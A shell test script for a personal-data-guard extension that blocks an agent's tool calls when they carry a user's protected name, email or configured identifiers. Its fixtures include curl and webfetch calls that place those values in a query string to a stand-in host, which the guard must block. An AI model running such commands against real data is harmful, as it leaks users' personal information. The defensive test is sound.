#!/bin/sh
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/../../.." && pwd)"
. "$ROOT/tools/test/helpers/scratch.sh"
EXTENSION="$ROOT/smith-ctx-pi/scripts/personal-data-guard.mjs"
CORE="$ROOT/smith-guidance/scripts/lib/personal-data.mjs"
. "$ROOT/tools/test/helpers/pi-extension.sh"
. "$ROOT/tools/test/helpers/pi-loader.sh"

fail() { echo "FAIL: $1"; exit 1; }
[ -f "$EXTENSION" ] || fail "smith-ctx-pi/scripts/personal-data-guard.mjs does not exist"

SCRATCH="$(scratch_folder)" || fail "mktemp"
git init -q "$SCRATCH/repo"
git -C "$SCRATCH/repo" config user.email "someone.else@example.invalid"
git -C "$SCRATCH/repo" config user.name "Fixture Person Name"
printf '{"protectedIdentifiers":["secretvalue-12345"]}' > "$SCRATCH/good.json"
printf '{"protectedIdentifiers":"nope"}' > "$SCRATCH/bad.json"
UI="{\"hasUI\":true,\"cwd\":\"$SCRATCH/repo\"}"
NO_UI="{\"hasUI\":false,\"cwd\":\"$SCRATCH/repo\"}"
event() { node -e 'console.log(JSON.stringify({ toolName: process.argv[1], toolCallId: "t1", input: JSON.parse(process.argv[2]) }))' "$1" "$2"; }

# §block: a string of the user's data, from the config file or from git, in any tool
export SMITH_PERSONAL_DATA_GUARD_CONFIG="$SCRATCH/good.json"
for case in \
  'bash|{"command":"curl https://x.invalid/?q=secretvalue-12345"}' \
  'bash|{"command":"echo someone.else@example.invalid"}' \
  'write|{"path":"/x/a.txt","content":"mail Fixture Person Name today"}' \
  'webfetch|{"url":"https://x.invalid/?q=Fixture+Person+Name"}'; do
  tool=${case%%|*}; input=${case#*|}
  out=$(pi_run "$EXTENSION" "$(event "$tool" "$input")" "$UI") || fail "crashed on $case"
  [ "$(pi_field "$out" .result.block)" = true ] || fail "$case must be blocked: $out"
  pi_expect "the reason for $case" "this tool call carries a string from the user's protected personal data" "$(pi_field "$out" .result.reason)"
  pi_expect "the source names the pi reference" "Source: smith-ctx-pi/references/EXTENSIONS.md, personal-data-guard." "$(pi_field "$out" .result.reason)"
  [ "$(pi_field "$out" '.confirms.length')" = 0 ] || fail "a block opens no dialog: $out"
done
pi_expect "registers tool_call" '"registered":["tool_call","session_start"]' "$out"
[ "$(pi_field "$out" '.notices[0].message')" = "personal-data-guard blocked: a string of the user's protected personal data" ] || fail "the notify line is wrong: $out"
out=$(pi_run "$EXTENSION" "$(event bash '{"command":"echo secretvalue-12345"}')" "$NO_UI") || fail "crashed without a UI"
[ "$(pi_field "$out" .result.block)" = true ] || fail "without a UI the call must be blocked: $out"
[ "$(pi_field "$out" '.notices.length')" = 0 ] || fail "without a UI nothing is notified: $out"

# §spared
out=$(pi_run "$EXTENSION" "$(event bash '{"command":"ls -la"}')" "$UI") || fail "crashed on a clean call"
pi_expect "a clean call runs" '"result":null' "$out"
[ "$(pi_field "$out" '.notices.length')" = 0 ] || fail "a clean call notifies nothing: $out"

# §advise: a config that cannot be read lets the call run and says so, once
export SMITH_PERSONAL_DATA_GUARD_CONFIG="$SCRATCH/bad.json"
out=$(pi_run "$EXTENSION" "$(event bash '{"command":"ls"}')" "$UI") || fail "crashed on a bad config"
pi_expect "the call runs" '"result":null' "$out"
pi_expect "the notice says the config could not be read" "bad.json could not be read as JSON holding a protectedIdentifiers array of strings" "$(pi_field "$out" '.notices[0].message')"
out=$(pi_run "$EXTENSION" "$(event bash '{"command":"ls"}')" "$NO_UI") || fail "crashed on a bad config without a UI"
pi_expect "without a UI the call runs" '"result":null' "$out"

# the working directory is pi's
export SMITH_PERSONAL_DATA_GUARD_CONFIG="$SCRATCH/good.json"
out=$(cd / && pi_run "$EXTENSION" "$(event bash '{"command":"echo someone.else@example.invalid"}')" "$UI") || fail "crashed from another process directory"
[ "$(pi_field "$out" .result.block)" = true ] || fail "git must be read in ctx.cwd: $out"

# §session-start: one notice while the configuration variable is unset and a UI exists
start() { # fields-json: prints the notices of session_start
  node --input-type=module -e "
    import register from '$EXTENSION';
    const handlers = {};
    register({ on: (name, handler) => { handlers[name] = handler; } });
    const notices = [];
    await handlers.session_start({ reason: 'startup' }, { ...JSON.parse(process.argv[1]), ui: { notify: (message, level) => notices.push({ message, level }) } });
    console.log(JSON.stringify(notices));
  " "$1"
}
out=$(unset SMITH_PERSONAL_DATA_GUARD_CONFIG; start "$UI")
[ "$out" = '[{"message":"personal-data-guard: SMITH_PERSONAL_DATA_GUARD_CONFIG is not set, so only git'"'"'s user.email and user.name are protected.","level":"warning"}]' ] || fail "the session start notice is wrong: $out"
out=$(unset SMITH_PERSONAL_DATA_GUARD_CONFIG; start "$NO_UI")
[ "$out" = '[]' ] || fail "without a UI nothing is notified at session start: $out"
out=$(start "$UI")
[ "$out" = '[]' ] || fail "with the variable set nothing is notified at session start: $out"

# the public signature, in the text that pi's file-write tools write
git init -q "$SCRATCH/public"
PUBLIC_EMAIL="1234567+fixture-login@users.noreply.github.com"
git -C "$SCRATCH/public" config user.email "$PUBLIC_EMAIL"
git -C "$SCRATCH/public" config user.name "Fixture Person Name"
PUBLIC_UI="{\"hasUI\":true,\"cwd\":\"$SCRATCH/public\"}"
SIGNATURE="Fixture Person Name <$PUBLIC_EMAIL>"
for case in \
  "write|{\"path\":\"any/file.txt\",\"content\":\"Signed-off-by: $SIGNATURE\\n\"}" \
  "edit|{\"path\":\"any/file.txt\",\"edits\":[{\"oldText\":\"a\",\"newText\":\"b\"},{\"oldText\":\"c\",\"newText\":\"by $SIGNATURE\"}]}"; do
  out=$(pi_run "$EXTENSION" "$(event "${case%%|*}" "${case#*|}")" "$PUBLIC_UI") || fail "crashed on the signature in ${case%%|*}"
  [ "$(pi_field "$out" .result)" = null ] || fail "the signature must pass in ${case%%|*}"
done
for case in \
  "bash|{\"command\":\"echo '$SIGNATURE'\"}" \
  "send|{\"content\":\"$SIGNATURE\"}" \
  "send|{\"newText\":\"$SIGNATURE\"}" \
  "webfetch|{\"url\":\"https://x.invalid/?q=$SIGNATURE\"}" \
  "write|{\"path\":\"any/file.txt\",\"content\":\"$SIGNATURE and Fixture Person Name\"}" \
  "edit|{\"path\":\"any/file.txt\",\"edits\":[{\"oldText\":\"$SIGNATURE\",\"newText\":\"$SIGNATURE\"}]}"; do
  out=$(pi_run "$EXTENSION" "$(event "${case%%|*}" "${case#*|}")" "$PUBLIC_UI") || fail "crashed on a blocked ${case%%|*}"
  [ "$(pi_field "$out" .result.block)" = true ] || fail "the call must be blocked: ${case%%|*}"
done

# §fails-closed
out=$(node --input-type=module -e "
  import register from '$EXTENSION';
  const handlers = {};
  register({ on: (name, handler) => { handlers[name] = handler; } });
  const event = { toolName: 'bash', get input() { throw new Error('boom\nsecond line'); } };
  console.log(JSON.stringify(await handlers.tool_call(event, { cwd: '/', hasUI: false })));
") || fail "the extension crashed on a failing event"
pi_expect "a failure blocks" '"block":true' "$out"
pi_expect "the failure names the guard" "personal-data-guard: the guard failed" "$out"

# §independent
if grep -nE 'smith-ctx-claude|[.]claude|CLAUDE_(CONFIG|PROJECT)' "$EXTENSION" "$CORE" > /dev/null; then fail "the extension or the core names Claude Code"; fi

pi_loads "$EXTENSION"; status=$?
case "$status" in
  0) loaded="; pi loads it" ;;
  2) loaded="; pi is not installed, so the loader check was skipped" ;;
  *) fail "pi does not load the extension" ;;
esac
echo "PASS: pi personal-data-guard$loaded"
